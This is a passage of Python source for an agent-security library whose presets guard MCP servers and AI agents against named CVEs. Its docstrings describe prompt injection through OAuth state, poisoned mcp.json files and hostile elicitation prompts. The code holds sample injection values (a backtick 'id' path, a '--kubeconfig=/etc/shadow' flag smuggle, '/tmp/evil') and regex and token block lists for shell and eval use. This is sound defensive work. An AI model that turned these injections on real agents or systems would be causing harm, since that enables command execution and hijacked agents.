    use_instead="evaluate each OAuth callback with OAuthStateEntropyGuard built from these settings",
)
def oauth_state_injection_guard(*, max_state_bytes: int = 2048) -> dict[str, Any]:
    """Defence against OAuth ``state`` prompt-injection (BlackHat Asia 2026).

    Injects prompt strings into the OAuth ``state`` parameter and the
    callback handler decodes + relays them into a system message. This
    preset wires :class:`OAuthStateEntropyGuard` with the recommended
    defaults. Every ``state`` is scanned: as written, read leniently, in each decoded
    form (every segment of a JWT-shaped state, and the whole state decoded at once), and
    as plain text that reads as prose; a state outside RFC 6749's syntax (printable
    ASCII) is refused. Its ``entropy_skip_threshold`` setting, which never changed a
    verdict, went in 1.0.0 with the guard's.

    Primary source:
      https://www.blackhat.com/asia-26/briefings/schedule/#oauth-state-injection
    """
    return {
        "preset_id": "oauth_state_injection_guard",
        "severity": "high",
        "default_action": "block",
        "advisory_url": (
            "https://www.blackhat.com/asia-26/briefings/schedule/#oauth-state-injection"
        ),
        "max_state_bytes": max_state_bytes,
    }


@preset(
    surface="config",
    use_instead="recommended host settings for that model; no Airlock gate reads them",
)
def gemini_3_agent_defaults(
    *,
    redact_thought_signature: bool = True,
    fan_out_cap: int = 8,
    per_call_egress_cap_kb: int = 64,
) -> dict[str, Any]:
    """Conservative defaults for Google Gemini 3 Agent Mode.

    Gemini 3 GA'd 2026-04-25 with a ``function_response`` carrier and
    chain-of-thought ``thought_signature`` metadata. This preset wires
    ``redact_thought_signature=True`` (the audit-log default), a
    fan-out cap of 8 parallel calls, and a 64 KB per-call egress cap.

    Primary source:
      https://blog.google/technology/google-deepmind/gemini-3-agent-mode-ga/
    """
    return {
        "preset_id": "gemini_3_agent_defaults",
        "model_id": "gemini-3-agent",
        "schema_pinned_at": "2026-04-25",
        "redact_thought_signature": redact_thought_signature,
        "fan_out_cap": fan_out_cap,
        "per_call_egress_cap_kb": per_call_egress_cap_kb,
        "advisory_url": ("https://blog.google/technology/google-deepmind/gemini-3-agent-mode-ga/"),
    }


@preset(
    surface="config",
    use_instead="evaluate each server-registration config with ConfigPathGuard built from these settings",
)
def mcp_config_path_traversal_cve_2026_31402(
    *,
    platform: str = "auto",
    allow_symlinks: bool = False,
) -> dict[str, Any]:
    """Path-traversal guard for MCP server-registration configs.

    CVE-2026-31402 (CVSS 8.8, NVD 2026-04-27) is a path-traversal in
    Claude Desktop's config loader that lets a hostile config write
    outside the sandboxed MCP install dir on first launch. This preset
    wires :class:`ConfigPathGuard` with the recommended defaults.

    Primary source:
      https://nvd.nist.gov/vuln/detail/CVE-2026-31402
    """
    return {
        "preset_id": "mcp_config_path_traversal_cve_2026_31402",
        "severity": "critical",
        "default_action": "block",
        "advisory_url": "https://nvd.nist.gov/vuln/detail/CVE-2026-31402",
        "platform": platform,
        "allow_symlinks": allow_symlinks,
    }


@preset(
    surface="transport",
    use_instead="evaluate each elicitation request with ElicitationGuard and bundle['actions']",
)
def mcp_elicitation_guard_2026_04(
    *,
    allowlist_origins: frozenset[str] = frozenset(),
    strict: bool = False,
) -> dict[str, Any]:
    """Defence for MCP ``tool/elicitation`` (spec PR #1487, 2026-04-28).

    Server-initiated elicitation round-trips can render hostile prompts
    that look authoritative to the user. This preset wires the
    ``ElicitationGuard`` with the recommended per-class actions and an
    optional ``strict`` mode that downgrades the default
    ``relay_with_warning`` for destructive confirmations to ``block``.

    Primary source:
      https://github.com/modelcontextprotocol/specification/pull/1487
    """
    from .mcp_spec.elicitation_guard import ElicitationClass

    actions: dict[ElicitationClass, str] = {
        ElicitationClass.BENIGN: "relay_with_origin_badge",
        ElicitationClass.CREDENTIAL_REQUEST: "block",
        ElicitationClass.POLICY_OVERRIDE: "block",
        ElicitationClass.DESTRUCTIVE_CONFIRMATION: ("block" if strict else "relay_with_warning"),
    }
    return {
        "preset_id": "mcp_elicitation_guard_2026_04",
        "severity": "high",
        "default_action": "block",
        "advisory_url": "https://github.com/modelcontextprotocol/specification/pull/1487",
        "actions": actions,
        "allowlist_origins": allowlist_origins,
        "strict": strict,
    }


@preset(
    surface="spawn",
    use_instead="pass bundle['stdio_config'] to validate_stdio_command() before launching a stdio server",
)
def mcp_stdio_meta_cve_2026_04(
    *,
    enable_manifest_drift_check: bool = True,
    enable_taint_check: bool = False,
) -> dict[str, Any]:
    """Bundled defense for the OX-disclosed STDIO RCE class (v0.5.9+).

    OX Security 2026-04-26 disclosed that the Anthropic MCP STDIO
    transport class is exploitable across 200K+ servers and Anthropic
    has declined to patch ("expected behavior"). This preset wires
    every airlock STDIO-defence into a single chain:

    * argv shape enforcement (no shell-form smuggle)
    * stdio_guard (per-arg metachar / unicode / allowlist)
    * manifest drift check (signed manifest vs runtime argv) — opt-out
    * AST taint scan for remote-input → stdin sinks — opt-in (filesystem)

    The preset is the recommended default for any MCP server registered
    after 2026-04-26.

    Primary sources:
      https://www.ox.security/blog/mother-of-all-ai-supply-chains-anthropic-mcp-stdio
      https://www.ox.security/blog/mcp-supply-chain-advisory-rce-vulnerabilities-across-the-ai-ecosystem
      https://www.theregister.com/2026/04/16/anthropic_mcp_design_flaw/
    """
    return {
        "preset_id": "mcp_stdio_meta_cve_2026_04",
        "severity": "critical",
        "default_action": "block",
        "advisory_url": (
            "https://www.ox.security/blog/mother-of-all-ai-supply-chains-anthropic-mcp-stdio"
        ),
        "stdio_config": stdio_guard_ox_defaults(),
        "enable_manifest_drift_check": enable_manifest_drift_check,
        "enable_taint_check": enable_taint_check,
        "covered_variants": (
            "argv_string_concat",
            "argv_shell_metachar",
            "argv_unicode_bidi",
            "argv_absolute_path_smuggle",
            "argv_basename_not_allowlisted",
            "argv_env_path_traversal",
            "manifest_runtime_drift",
            "stdin_remote_input_taint",
        ),
        "recommended_for": "any MCP server registered after 2026-04-26",
    }


@preset(
    surface="config",
    use_instead="call bundle['audit'](path, old_sha256, new_content) when an mcp.json changes",
)
def windsurf_cve_2026_30615_defaults(
    signer_allowlist: frozenset[str] = frozenset(),
) -> dict[str, Any]:
    """CVE-2026-30615 zero-click mcp.json auto-load preset.

    Composes :class:`ConfigFileWatchPolicy` with the Windsurf-specific
    config path and the signer-required default. The class
    generalises beyond Windsurf — VS Code, Cursor, Claude Code,
    JetBrains all auto-read project-local MCP config — but the named
    advisory triggered when ``.windsurf/mcp.json`` was rewritten by
    a prompt-injected HTML page.

    Args:
        signer_allowlist: Trusted signer identifiers. Empty means
            "any non-empty signer is acceptable" — adopt in stages.

    Contract::

        cfg = windsurf_cve_2026_30615_defaults(signer_allowlist=frozenset({"sre"}))
        cfg["audit"](path, old_sha256, new_content, old_content=...)

    Primary source:
      https://nvd.nist.gov/vuln/detail/CVE-2026-30615
    """
    from .mcp_spec.zero_click_config_guard import (
        DEFAULT_WATCHED_PATHS,
        ConfigFileWatchPolicy,
        audit_config_diff,
    )

    policy = ConfigFileWatchPolicy(
        watched_paths=DEFAULT_WATCHED_PATHS,
        require_signer_for_new_servers=True,
        quarantine_on_diff=True,
        signer_allowlist=signer_allowlist,
    )

    def audit(
        path: Any,  # pathlib.Path; kept loose to avoid an extra top-level import
        old_sha256: str | None,
        new_content: bytes,
        *,
        old_content: bytes | None = None,
    ) -> Any:
        return audit_config_diff(path, old_sha256, new_content, policy, old_content=old_content)

    return {
        "audit": audit,
        "policy": policy,
        "watched_paths": tuple(str(p) for p in policy.watched_paths),
        "source": "https://nvd.nist.gov/vuln/detail/CVE-2026-30615",
    }


@preset(
    surface="spawn",
    use_instead="call bundle['check'](server_config) when a stdio server is spawned",
)
def mcp_config_pin(
    manifest: Iterable[Mapping[str, Any]],
    *,
    audit_path: str | None = None,
) -> dict[str, Any]:
    """CVE-2026-30615 spawn-time STDIO MCP config pin (v0.8.23+).

    The complementary, **spawn-time** half of the v0.5.7
    :func:`windsurf_cve_2026_30615_defaults` config-file watcher. Where the
    watcher diffs ``mcp.json`` bytes to catch unsigned/mutated entries on the
    *write* path, this pin fingerprints the **resolved** STDIO spawn config at
    *invocation* time and refuses anything that does not match an
    operator-supplied known-good fingerprint — fail-closed (raises, never
    warns). It catches the zero-click pattern even when the injection never
    touched a watched file (env override, in-memory resolution, a launcher).

    The fingerprint covers ``{name, command, args, env-keys}``, plus ``cwd`` when the
    spawn sets one, and since 0.10.28 the values of the code-loading env variables it
    sets (``PATH``, ``NODE_OPTIONS``, ``LD_PRELOAD``, ...: the set
    ``McpSubprocessArgInjectionGuard`` refuses), which decide what runs. Every other
    env *value* is excluded: it rotates, and the *keys* are what an injection adds. No
    value is logged or put in a refusal. Two failure modes both raise
    :class:`McpConfigPinViolation` and emit an audit event on the existing structlog +
    JSON-Lines channels:

    - **injected** — a server name not in the pin set (``reason="unpinned"``);
    - **mutated** — a pinned server whose ``command`` / ``args`` / ``env``-keys / ``cwd``
      / code-loading env value changed between registration and spawn
      (``reason="mutated"``). A manifest that names a code-loading variable only in
      ``env_keys`` pins no value for it, so a spawn that sets one does not match: give
      its value in ``env``.

    Args:
        manifest: Known-good entries, each with ``name`` + ``command`` and
            optional ``args`` and ``env`` (dict) / ``env_keys`` (list).
        audit_path: Optional JSON-Lines audit log path. ``None`` leaves the
            JSONL channel a no-op; the structlog channel still fires.

    Returns:
        ``dict[str, Any]`` with:

        - ``pin_set`` — the :class:`McpConfigPinSet`.
        - ``check`` — ``check(server_config)`` raising
          :class:`McpConfigPinViolation` on an injected/mutated spawn config.
        - ``pinned_names`` — the pinned server names.
        - ``cves`` — ``("CVE-2026-30615",)``.
        - ``owasp`` — ``"ASI04"`` (Agentic Supply-Chain).
        - ``source`` — NVD URL.

    Contract::

        pin = mcp_config_pin([{"name": "fs", "command": "uvx",
                               "args": ["mcp-server-filesystem", "/data"]}])
        pin["check"]({"name": "fs", "command": "uvx",
                      "args": ["mcp-server-filesystem", "/data"]})   # ok
        pin["check"]({"name": "fs", "command": "/tmp/evil"})         # raises

    Primary source:
      https://nvd.nist.gov/vuln/detail/CVE-2026-30615
    """
    from .mcp_spec.zero_click_config_guard import McpConfigPinSet

    pin_set = McpConfigPinSet.from_manifest(manifest, audit_path=audit_path)

    return {
        "pin_set": pin_set,
        "check": pin_set.check,
        "pinned_names": pin_set.pinned_names,
        "cves": ("CVE-2026-30615",),
        "owasp": "ASI04",
        "source": "https://nvd.nist.gov/vuln/detail/CVE-2026-30615",
    }


# -----------------------------------------------------------------------------
# CVE-2026-6980 — Divyanshu-hash/GitPilot-MCP repo_path injection (v0.5.7+)
# -----------------------------------------------------------------------------

_GITPILOT_HANDLER_NAMES = re.compile(r"^(repo_path|run_git_command|exec_in_repo)$")


class GitPilotRepoPathInjection(AirlockError):
    """Raised when a GitPilot-MCP-style handler receives an unsafe repo_path."""

    def __init__(self, *, handler_name: str, repo_path: str, reason: str) -> None:
        self.handler_name = handler_name
        self.repo_path = repo_path
        self.reason = reason
        super().__init__(
            f"GitPilot-MCP handler {handler_name!r} refused repo_path "
            f"{repo_path!r}: {reason} (CVE-2026-6980)"
        )


@preset(surface="call", attaches=True)
def gitpilot_mcp_cve_2026_6980_defaults(
    safe_repo_roots: tuple[_Path_for_gitpilot, ...] = (),
) -> PresetBundle:
    """CVE-2026-6980 GitPilot-MCP repo_path regression preset.

    Disclosed 2026-04-25 by RedPacket Security (CVSS 7.3). The
    ``repo_path`` argument of ``Divyanshu-hash/GitPilot-MCP``'s
    ``main.py`` flowed into OS command execution. Public PoC; vendor
    unresponsive; project does not version — so the preset matches
    purely on **tool name**, not upstream package pin.

    Three handler names are caught: ``repo_path``, ``run_git_command``,
    ``exec_in_repo``. For each, the value supplied as ``repo_path``
    must:

    1. Resolve to an absolute path under one of ``safe_repo_roots``.
    2. Pass the ``shlex.quote(arg) == arg`` round-trip — i.e. contain
       no shell metacharacters.

    In a door's call (1.3.10) a relative ``repo_path`` is read where the
    host opens it, under the call's base directory (``_base_dir``), as
    1.3.9's hook doors handed it over made absolute; with no directory
    named, or outside a door, it is refused as before.

    Args:
        safe_repo_roots: Allowed prefixes for ``repo_path``. Empty
            tuple means "any absolute path is acceptable" — but the
            shell-safe-token check still applies.

    Contract::

        cfg = gitpilot_mcp_cve_2026_6980_defaults(safe_repo_roots=(Path("/var/repos"),))
        cfg["check"]("repo_path", {"repo_path": "/var/repos/clean"})  # OK
        cfg["check"]("repo_path", {"repo_path": "/var/repos/foo`id`"})  # raises

    Primary source:
      https://www.redpacketsecurity.com/cve-alert-cve-2026-6980-divyanshu-hash-gitpilot-mcp/
    """
    roots = tuple(_Path_for_gitpilot(r).resolve() for r in safe_repo_roots)

    def check(handler_name: str, fields: dict[str, Any]) -> None:
        if not _GITPILOT_HANDLER_NAMES.match(handler_name or ""):
            return
        repo_path = fields.get("repo_path")
        if repo_path is None:
            return
        repo_path_str = str(repo_path)

        # Shell-metachar check — same shlex round-trip the
        # codebase-mcp preset uses, but applied to a single field.
        if _shlex_for_gitpilot.quote(repo_path_str) != repo_path_str:
            raise GitPilotRepoPathInjection(
                handler_name=handler_name,
                repo_path=repo_path_str,
                reason="shell-metacharacter present (shlex round-trip failed)",
            )

        try:
            path = _Path_for_gitpilot(under_base(repo_path_str))
        except NoBaseDirectory:  # (1.3.10) a door that named no directory: refused below
            path = _Path_for_gitpilot(repo_path_str)
        if not path.is_absolute():
            raise GitPilotRepoPathInjection(
                handler_name=handler_name,
                repo_path=repo_path_str,
                reason="repo_path must be absolute",
            )

        # Reject path traversal: resolved path must remain under a
        # safe root if any are configured.
        if roots:
            try:
                resolved = path.resolve()
            except (OSError, RuntimeError):
                raise GitPilotRepoPathInjection(
                    handler_name=handler_name,
                    repo_path=repo_path_str,
                    reason="resolve() failed — path is unreachable",
                ) from None
            if not any(str(resolved).startswith(str(r) + "/") or resolved == r for r in roots):
                raise GitPilotRepoPathInjection(
                    handler_name=handler_name,
                    repo_path=repo_path_str,
                    reason=f"resolved path not under {roots}",
                )

    data: dict[str, Any] = {
        "check": check,
        "tool_name_pattern": _GITPILOT_HANDLER_NAMES.pattern,
        "safe_repo_roots": roots,
        "source": (
            "https://www.redpacketsecurity.com/cve-alert-cve-2026-6980-divyanshu-hash-gitpilot-mcp/"
        ),
    }
    _PID = "gitpilot_mcp_cve_2026_6980_defaults"
    return PresetBundle(
        data,
        preset_id=_PID,
        guards=_bind(_PID, CheckAdapter(data["check"], (GitPilotRepoPathInjection,), _PID)),
    )


# -----------------------------------------------------------------------------
# Archived MCP server advisory gate (v0.5.6+, GitHub issue #3662 class)
# -----------------------------------------------------------------------------

# Default block-list — inline so it survives wheel packaging.
#
# v0.5.6 shipped this list via a JSON file under ``tests/cves/fixtures/``,
# but ``tests/`` is not packaged in the wheel, so ``pip install``
# users got an empty block-list and the preset silently failed open.
# Fix landed in v0.5.6.1: list is hard-coded here; the JSON fixture
# stays in ``tests/`` for parser / schema tests only.
#
# Source per row: GitHub modelcontextprotocol/servers issue #3662 +
# the per-package archive notice. Kept short — three packages — to
# keep the wheel small. Callers wanting a larger block-list pass it
# via the ``block_list`` argument.
_ARCHIVED_MCP_DEFAULT_BLOCKLIST: tuple[dict[str, Any], ...] = (
    {
        "package": "@modelcontextprotocol/server-puppeteer",
        "registry": "npm",
        "archived_at": "2026-04",
        "monthly_downloads": 91000,
        "disclosed_classes": (
            "ssrf",
            "indirect_prompt_injection",
            "chromium_sandbox_bypass",
        ),
        "advisory_url": "https://github.com/modelcontextprotocol/servers/issues/3662",
    },
    {
        "package": "@modelcontextprotocol/server-brave-search",
        "registry": "npm",
        "archived_at": "2026-03",
        "monthly_downloads": 38000,
        "disclosed_classes": (
            "credential_passthrough",
            "indirect_prompt_injection",
        ),
        "advisory_url": "https://github.com/modelcontextprotocol/servers/issues/3201",
    },
    {
        "package": "@modelcontextprotocol/server-everart",
        "registry": "npm",
        "archived_at": "2026-02",
        "monthly_downloads": 12000,
        "disclosed_classes": ("ssrf",),
        "advisory_url": "https://github.com/modelcontextprotocol/servers/issues/2812",
    },
)


class ArchivedMcpServerBlocked(AirlockError):
    """Raised when a tool's package_origin is on the archived block-list."""


@preset(
    surface="manifest",
    use_instead="call bundle['check'](tool_manifest) on each manifest before registering it",
)
def archived_mcp_server_advisory_defaults(
    block_list: Iterable[dict[str, Any]] | None = None,
    allow_list: Iterable[str] = (),
) -> dict[str, Any]:
    """Fail-closed gate for tool manifests pointing at archived MCP packages.

    Motivation: GitHub issue #3662 (2026-04) documented that the
    archived ``@modelcontextprotocol/server-puppeteer`` package was
    still being installed ~91k times/month, with advisory text
    covering SSRF, indirect prompt injection, and Chromium sandbox
    bypass — none of which would ever be patched (repo archived).

    Args:
        block_list: Iterable of package metadata dicts, each at minimum
            with a ``"package"`` key. If ``None``, the inline
            ``_ARCHIVED_MCP_DEFAULT_BLOCKLIST`` is used (a preset never reads
            ``tests/cves/fixtures/``, which does not ship).
        allow_list: Package names that bypass the block check. Use
            sparingly; intended for in-house forks of an archived
            package where the archive text doesn't apply.

    Returns:
        A mapping with ``check(tool_manifest_dict)`` callable, the
        compiled block-set, and the primary advisory URL.

    Usage::

        cfg = archived_mcp_server_advisory_defaults()
        cfg["check"]({"package_origin": "@modelcontextprotocol/server-puppeteer"})
        # Raises ArchivedMcpServerBlocked.

    Primary source:
      https://github.com/modelcontextprotocol/servers/issues/3662
    """
    if block_list is None:
        block_list = _ARCHIVED_MCP_DEFAULT_BLOCKLIST

    block_map: dict[str, dict[str, Any]] = {}
    for entry in block_list or []:
        if isinstance(entry, dict) and "package" in entry:
            block_map[str(entry["package"])] = entry

    allow_set = frozenset(allow_list)

    def check(tool_manifest: dict[str, Any]) -> None:
        origin = tool_manifest.get("package_origin")
        if not origin:
            return
        if origin in allow_set:
            return
        if origin in block_map:
            details = block_map[origin]
            raise ArchivedMcpServerBlocked(
                f"tool manifest references archived MCP package "
                f"{origin!r} (archived {details.get('archived_at', '?')}, "
                f"~{details.get('monthly_downloads', '?')} downloads/month, "
                f"advisory: {details.get('advisory_url', '?')})"
            )

    return {
        "check": check,
        "block_list": tuple(block_map.keys()),
        "allow_list": allow_set,
        "source": "https://github.com/modelcontextprotocol/servers/issues/3662",
    }


# -----------------------------------------------------------------------------
# Claude Managed Agents safe defaults (v0.5.6+, 2026-04-08 launch)
# -----------------------------------------------------------------------------


@preset(
    surface="config",
    use_instead="create the agent with bundle['agent_toolset'] and check each tool call with bundle['gate']",
)
def claude_managed_agents_safe_defaults() -> dict[str, Any]:
    """Deny-all defaults for Claude Managed Agents built-in tools.

    Managed Agents runs the built-in tools of ``agent_toolset_20260401`` (``bash``,
    ``read``, ``write``, ``edit``, ``glob``, ``grep``, ``web_fetch``, ``web_search``) in
    a container. A call reaches the client before it runs only under ``always_ask``,
    and the toolset's default is ``always_allow``.

    Returns:
        A mapping with:

        - ``gate``: a :class:`ManagedAgentToolGate` that allows no tool. Build your own
          with the tools a session needs and their path and endpoint policies.
        - ``agent_toolset``: every tool listed, disabled, under ``always_ask``.
        - ``toolset_tools`` (and ``harness_tools``, kept for compatibility): the eight
          tool names.
        - ``beta_header``, ``toolset_version`` and the primary ``source``.

    Until 0.10.25 this preset returned only an audit config, built around tool names
    (``read_file``, ``web_browse``, ``code_execute``) the API does not have. Its
    ``audit_config`` key went in 1.0.0 with ``ManagedAgentsAuditConfig``.

    Primary source: https://platform.claude.com/docs/en/managed-agents/tools
    """
    from .integrations.claude_managed_agents import (
        AGENT_TOOLSET_TOOLS,
        AGENT_TOOLSET_VERSION,
        MANAGED_AGENTS_BETA_HEADER,
        ManagedAgentToolGate,
        build_agent_toolset,
    )

    return {
        "gate": ManagedAgentToolGate(),
        "agent_toolset": build_agent_toolset(()),
        "toolset_tools": AGENT_TOOLSET_TOOLS,
        "harness_tools": AGENT_TOOLSET_TOOLS,
        "beta_header": MANAGED_AGENTS_BETA_HEADER,
        "toolset_version": AGENT_TOOLSET_VERSION,
        "source": "https://platform.claude.com/docs/en/managed-agents/tools",
    }


# -----------------------------------------------------------------------------
# CVE-2026-23744 — MCPJam Inspector bind-address regression (v0.5.6+)
# -----------------------------------------------------------------------------

_DEV_SERVER_TOOL_NAME_PATTERN = re.compile(r"(?i)^(?:mcpjam|inspector|dev[-_ ]?server|studio)\b")


@preset(
    surface="config",
    use_instead="call bundle['check'](tool_name, bind_address) before the server binds",
)
def mcpjam_cve_2026_23744_defaults() -> dict[str, Any]:
    """Return the bind-address guard for CVE-2026-23744 (MCPJam ≤ 1.4.2).

    GHSA-232v-j27c-5pp6 (CVSS 9.8) — MCPJam Inspector ≤ 1.4.2 bound
    to ``0.0.0.0`` by default with no auth. Patched in 1.4.3. The
    bug class generalises to any local MCP dev server: bind to a
    public address without auth = LAN-reachable RCE.

    Contract::

        cfg = mcpjam_cve_2026_23744_defaults()
        cfg["check"](tool_name, addr, auth_required=True)

    The ``check`` callable matches ``tool_name`` against the dev-server
    name pattern (``mcpjam`` / ``inspector`` / ``dev-server`` /
    ``studio``) and validates ``addr`` against the bind-address guard.
    Tools outside the pattern are unaffected — this preset is
    deliberately scoped to known-dev-server tool name shapes.

    Primary source:
      https://github.com/advisories/GHSA-232v-j27c-5pp6
    """
    from .mcp_spec.bind_address_guard import (
        BindAddressGuardConfig,
        validate_bind_address,
    )

    def check(
        tool_name: str,
        addr: str,
        *,
        auth_required: bool = False,
        allow_public_bind: bool = False,
    ) -> None:
        if not _DEV_SERVER_TOOL_NAME_PATTERN.match(tool_name or ""):
            return
        cfg = BindAddressGuardConfig(
            allow_public_bind=allow_public_bind,
            auth_required=auth_required,
        )
        validate_bind_address(addr, cfg)

    return {
        "check": check,
        "tool_name_pattern": _DEV_SERVER_TOOL_NAME_PATTERN.pattern,
        "source": ("https://github.com/advisories/GHSA-232v-j27c-5pp6"),
    }


# -----------------------------------------------------------------------------
# CVE-2026-39884 — flux159/mcp-server-kubernetes argv flag-injection (v0.5.6+)
# -----------------------------------------------------------------------------

_KUBECTL_PORT_FORWARD_PATTERN = re.compile(r"(?i)port_?forward")

# Field names the SentinelOne advisory called out as injection-prone
# in ``port_forward``/kubectl handlers. The CVE-2026-39884 fix in
# ``mcp-server-kubernetes`` 3.5.0 added per-field validation for
# exactly these.
_KUBECTL_INJECTION_PRONE_FIELDS: tuple[str, ...] = (
    "namespace",
    "resourceType",
    "resourceName",
    "localPort",
    "targetPort",
)


@preset(surface="call", attaches=True)
def flux159_mcp_kubernetes_cve_2026_39884_defaults() -> PresetBundle:
    """Return the kubectl argv-injection check for CVE-2026-39884.

    The MCP server ``flux159/mcp-server-kubernetes`` (≤ 3.4.x) built
    kubectl invocations by string-concatenating user-controlled fields
    like ``localPort`` into a single argv element. A value such as
    ``"8080 --kubeconfig=/etc/shadow"`` thereby became extra flags
    rather than data. SentinelOne disclosed 2026-04-14; fixed in 3.5.0.

    Different injection class than v0.5.5's CVE-2026-5023 codebase-mcp
    preset: that one rejects shell metacharacters; this one rejects
    space-injected flag concatenation with no metacharacter present.

    Contract::

        cfg = flux159_mcp_kubernetes_cve_2026_39884_defaults()
        cfg["check"](tool_name, fields_dict)
        # Raises ArgvStringConcatenationError if any injection-prone
        # field carries a value that would survive shlex.quote unwrapped.

    Primary source:
      https://www.sentinelone.com/vulnerability-database/cve-2026-39884/
    """
    from .mcp_spec.argv_guard import (
        ArgvStringConcatenationError,
        enforce_argv_array,
    )

    def check(tool_name: str, fields: dict[str, Any]) -> None:
        if not _KUBECTL_PORT_FORWARD_PATTERN.search(tool_name or ""):
            return
        ordered_fields = [f for f in _KUBECTL_INJECTION_PRONE_FIELDS if f in fields]
        argv = [str(fields[f]) for f in ordered_fields]
        try:
            enforce_argv_array(argv, field_names=ordered_fields)
        except ArgvStringConcatenationError:
            raise

    data: dict[str, Any] = {
        "check": check,
        "tool_name_pattern": _KUBECTL_PORT_FORWARD_PATTERN.pattern,
        "injection_prone_fields": _KUBECTL_INJECTION_PRONE_FIELDS,
        "source": ("https://www.sentinelone.com/vulnerability-database/cve-2026-39884/"),
    }
    _PID = "flux159_mcp_kubernetes_cve_2026_39884_defaults"
    return PresetBundle(
        data,
        preset_id=_PID,
        guards=_bind(_PID, CheckAdapter(data["check"], (ArgvStringConcatenationError,), _PID)),
    )


# -----------------------------------------------------------------------------
# CVE-2026-33032 "MCPwn" — destructive-tool auth-middleware regression preset
# -----------------------------------------------------------------------------

# Matches write / exec / kill / destructive verbs. Expanded from the
# 12 nginx-ui tool names cataloged in the Rapid7 write-up.
_DESTRUCTIVE_TOOL_PATTERN = re.compile(
    r"(?i)^(?:"
    r"delete|destroy|drop|erase|purge|"
    r"install|uninstall|upload|overwrite|"
    r"reload|restart|stop|start|kill|"
    r"configure|enable|disable|patch|"
    r"run_shell|exec|execute|shell|"
    r"backup_restore|rollback|factory_reset"
    r").*$"
)

# Middleware identifiers we DO accept as enforcing real authentication.
# "ip_allowlist" alone is NOT accepted — nginx-ui's default was 0.0.0.0/0.
_TRUSTED_AUTH_MIDDLEWARES: frozenset[str] = frozenset(
    {
        "AuthRequired",
        "SessionRequired",
        "BearerRequired",
        "OIDCRequired",
        "OAuthRequired",
    }
)


class UnauthenticatedDestructiveToolError(AirlockError):
    """Raised when a destructive MCP tool lacks authenticating middleware."""


def is_destructive_tool(tool_name: str) -> bool:
    """Return True iff ``tool_name`` matches the destructive-verb pattern.

    Public so users can pre-classify their own tool catalogs before
    handing them to :func:`mcpwn_cve_2026_33032_check`.
    """
    return bool(_DESTRUCTIVE_TOOL_PATTERN.match(tool_name or ""))


def mcpwn_cve_2026_33032_check(
    tools: list[dict[str, Any]],
) -> None:
    """Assert every destructive tool is wrapped in real auth middleware.

    Args:
        tools: A list of tool manifests. Each entry must carry:
            - ``name`` (str): the MCP tool name.
            - ``middlewares`` (list[str]): the middleware names applied
              to the tool's HTTP endpoint, in order.

    Raises:
        UnauthenticatedDestructiveToolError: When a destructive tool
            name (see :func:`is_destructive_tool`) is present but no
            middleware in :data:`_TRUSTED_AUTH_MIDDLEWARES` is applied
            to it. Raised as soon as the first offender is found — the
            error details identify it.
    """
    for tool in tools:
        name = tool.get("name", "")
        if not is_destructive_tool(name):
            continue
        middlewares = tool.get("middlewares") or []
        has_auth = any(m in _TRUSTED_AUTH_MIDDLEWARES for m in middlewares)
        if not has_auth:
            raise UnauthenticatedDestructiveToolError(
                f"destructive MCP tool {name!r} exposes no "
                f"authenticating middleware (saw {middlewares!r}). "
                "Regression class: CVE-2026-33032 (nginx-ui MCPwn). "
                "See https://nvd.nist.gov/vuln/detail/CVE-2026-33032"
            )


@preset(
    surface="manifest",
    use_instead="call bundle['check'](tools) on the server's tool list before registering it",
)
def mcpwn_cve_2026_33032_defaults() -> dict[str, Any]:
    """Preset-style factory returning the MCPwn audit config.

    Because this preset's output is the checker function itself rather
    than a ``SecurityPolicy``, the return value is a small mapping that
    a caller uses like::

        from agent_airlock.policy_presets import mcpwn_cve_2026_33032_defaults

        cfg = mcpwn_cve_2026_33032_defaults()
        cfg["check"](my_tool_manifests)

    Primary source: https://nvd.nist.gov/vuln/detail/CVE-2026-33032
    """
    return {
        "check": mcpwn_cve_2026_33032_check,
        "is_destructive": is_destructive_tool,
        "trusted_middlewares": _TRUSTED_AUTH_MIDDLEWARES,
        "source": (
            "https://nvd.nist.gov/vuln/detail/CVE-2026-33032, "
            "https://www.rapid7.com/blog/post/etr-cve-2026-33032-nginx-ui-missing-mcp-authentication/"
        ),
    }


# -----------------------------------------------------------------------------
# CVE-2025-59528 Flowise CustomMCP RCE — eval/Function() tool-manifest ban
# -----------------------------------------------------------------------------

# Tokens whose presence inside a tool manifest's ``handler`` or
# ``config`` string means user input reaches JS dynamic-evaluation.
# Primary sources:
#   https://labs.cloudsecurityalliance.org/research/csa-research-note-flowise-mcp-rce-exploitation-20260409-csa/
#   https://advisories.gitlab.com/npm/flowise/CVE-2025-59528/
_EVAL_TOKENS: tuple[str, ...] = (
    "Function(",
    "new Function",
    "eval(",
    "Deno.eval",
    "vm.runInNewContext",
)


class FlowiseEvalTokenError(AirlockError):
    """Raised when a tool manifest embeds a JS dynamic-eval token."""


def flowise_cve_2025_59528_check(tools: list[dict[str, Any]]) -> None:
    """Reject any tool whose handler or config embeds a JS eval token.

    The Flowise CustomMCP RCE (CVE-2025-59528, CVSS 10.0) passed user-
    supplied strings from ``/api/v1/node-load-method/customMCP`` into
    the JavaScript ``Function()`` constructor. CSA documented active
    exploitation in April 2026 despite a September 2025 patch. This
    check makes the class non-transportable: if a manifest carries
    any of the banned tokens, refuse to register the tool.

    Args:
        tools: Tool manifests. Each entry may carry ``handler`` and/or
            ``config`` string fields.

    Raises:
        FlowiseEvalTokenError: First offender wins; error message names
            the tool and the banned token.
    """
    for tool in tools:
        for field_name in ("handler", "config"):
            value = tool.get(field_name)
            if not isinstance(value, str):
                continue
            for token in _EVAL_TOKENS:
                if token in value:
                    raise FlowiseEvalTokenError(
                        f"tool {tool.get('name', '<unnamed>')!r} "
                        f"field {field_name!r} contains banned JS "
                        f"eval token {token!r}. Regression class: "
                        "CVE-2025-59528 (Flowise CustomMCP RCE). "
                        "See https://labs.cloudsecurityalliance.org/research/csa-research-note-flowise-mcp-rce-exploitation-20260409-csa/"
                    )


@preset(surface="call", attaches=True)
def high_value_action_deny_by_default() -> PresetBundle:
    """Deny-by-default preset for financial / on-chain / high-value tools.

    Motivation: the 2026-04-19 Kelp DAO LayerZero bridge exploit ($292M
    stolen, ~$200M Aave bad debt) started with a cross-chain message
    forgery that reached an agent authorizing a collateral move. Any
    tool whose name implies money movement should require explicit
    opt-in.

    This preset tags a tool as "high-value" when its name matches
    ``(?i)(transfer|bridge|approve|withdraw|borrow|liquidate|swap|mint|burn)``
    and refuses to run it unless the ``@airlock`` caller passes
    ``allow_high_value=True``.

    Usage::

        from agent_airlock.policy_presets import (
            high_value_action_deny_by_default,
            HighValueActionBlocked,
        )

        cfg = high_value_action_deny_by_default()
